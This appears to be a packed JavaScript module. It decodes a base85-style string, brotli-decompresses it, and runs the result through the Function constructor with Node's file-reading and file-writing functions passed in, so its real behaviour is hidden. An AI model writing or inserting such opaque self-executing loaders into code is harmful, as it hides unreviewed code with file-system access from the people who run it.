import{
readdirSync as q,
readFileSync as t,
mkdirSync as u,
writeFileSync as v
}from'fs'
import z from'zlib'
const p='0>w;\\166JtM/tH9oAjkT0/hTk3A-ciikVT\\[;M6*v2{kOaUN33:3OlBwUdj3[ydSpn;E3Gb6ferD+u[U]--G,<*+6AIzXkq)7VUCh5pLWUaWcBVcc;7mI]2@;DdZ=o`b+NYLLn7SPY08-l\\Yn8zudIr]gXH+gdpdZ7s6?Yub[hU.sf`Q3ESx<V?EhZF@sW1|_tg3;cM:l67Ou+/kOd5rJ`=aXkLF;8Wd0HV-ADgtE-seV5q[+dWFtW0^=(L?56GT68D]Sn\\]3Ro2<a8VWAGc5cz?ymbmUZac(a+-L:2jX[nooyy.Jak^WN^`CX[Uex6I+rpAG)_K2>2w0:m1XwaT[LKX|ml>XHDF/K(?@ll\\Xdc*D3@]t=4i@FF?A^q:@aAHg^{M7.Xx[W8AiLh1i+dusbtS/9inImSroW6U1:*Q\\I2yCV_==3-[W*>EDW<f0tw5ty+exEg-@pJP6v-tf<>ioQW>@Z2y2HE^fw7oB^TUldTPiE<F8/QwD\\3).G;fv=-EysWk+T0_^dt(7*b*2dc(aK4Jp46_*wSARrB@ti?kfN08qb3sNm=WhyAXZq2VV)hkBs1[3eZsXs8LL)Jz2ny8EUsFF>m/bGD<s0irVKdw]Ory=V(AWSX?jEmpB@|qEQBD.9UgYH:TH=W|^F|^G9u)Rk`Xo?1>G9`azvGW{5^ab>`;WvWi?Y\\:mCCv1PACt2A[Q6I:7G)N\\=vl\\CO4YQ{(z+>@E]N|0FbWFIAN_8j^nKJ\\g_/h=@jI8/n{PAntR9>W@g)ZEnRiwi^7LB/ZSh/^?B7IbQGbOasAfJzMWW?*tH]1-f)awtfsjo(0Ua0(3^CktubpLnf8afb0BpF].biGyJue{IQpz().VCk/WbY.I>JXk]<UmuIjx9V+qRfSb.z\\L*YlIvQs{5`bJ93lIMPFO5NESY0HiArC_Br^+p(,HqAk>0llR5YaAbE{o{r\\rnVt3RQL0S^vz.u\\hv;2*8s|Z;C{pD6L7\\wf7c9A*\\wf)RLAGf@Jxa]sP?Bq5{+cZNFEDDtOe3@s>0D4hRMsba?ep\\RtjTs1Qr@gS37=>_VL@;9C2.KFAfCwVq9>aPIr?@*^KdhPmsj=``K;lru*M0>lGJy_/Z)ghRrzop]LHVf,YhLbm?EN[WL;]9/P=b^=0=P5@HhdI_<pL+hE?,0=dwOcH8Www,OpUzX7oWT(r(D<\\6TXix{n>n=+J\\:_Z(cFZZ6yZL|aO5g<75=Qv@v9-Ph:Jr/heBMj_CJq1Da4MdW[l*w6^1D\\<0zSR|N?Iv1fpDT4<WAleHU[>jIGgpt_Sn.1i7BeZ@uR{0JFjJ*([D=lg?-/:V6v>zV+VzGs\\a`[lgE4.sgh[5eSf^;>O>K+?^^+NGJS*2AKvt.>74=G?d,7YV3+ob+`6zxiDSQ0liPspGANwl:,.?dyBym-eA8p=9)EP`twj/rrKVqqn,n_vFno1gy|6u;,Zk7cUYAw+5A+TA`FVMRu.QT_9;[]UC6k>ZcR|fS][BsYgW`+zj|\\H:+AuCCJAszO]W]<nxmNxOGM`F:eLCkuQ`{aTNT2i4Zpn8UAtVDqGPQo_/(aTF:kJKIBe6l\\cN.`l(Xw46(W=8`1w0.`n1L7bmIuvxigLmI)9DmjhDj<,Q,8ssNjumUory.fLIjLn]s3V-2D>GE7VR[{QtG\\OG7w]@nT(h9J7b17WA+AnIn0efO^wEl`;5/ptwPlm(703Ck)C^n5Fl[2>kb.x:1D-[Z,U)gJVlemQN|L[f/<<7:EGMX*.Nulk7^7MuHIquM3P*j8-/F]l0zt{E92p+my)>PmSoJhDKu)zXIqf)BF)Myb5a_aT\\Fp*^^y2{=FfOCJMlL-1ANsn:7koM]YCkni=M);FSa]jRJ^_RGZu2Vs|I`aGrYi?uQ7QvE4,)UfBxsBVHn8TV>Wo6>0@C-Q(kl-S>)yd_2c;d;x4)TuLN+Aa(CmL5LuvGyZ6JOj)|md9y0)fgODa@A/P9-x4QEFm{1p-4=i2+i[XeJH)rTeWx?pMnL61V-4lPdL-/+EKgbx('
let b=[]
let i
i=0
let j
let x
for(;i<p.length;i+=5){
x=0
for(j=0;j<5;)
x=x*85+p.charCodeAt(i+j++)-40
b.push(x>>24,x>>16&255)
b.push(x>>8&255,x&255)
}
b.length=1619
Function('q,t,u,v',
z.brotliDecompressSync(
Buffer.from(b)))(q,t,u,v)
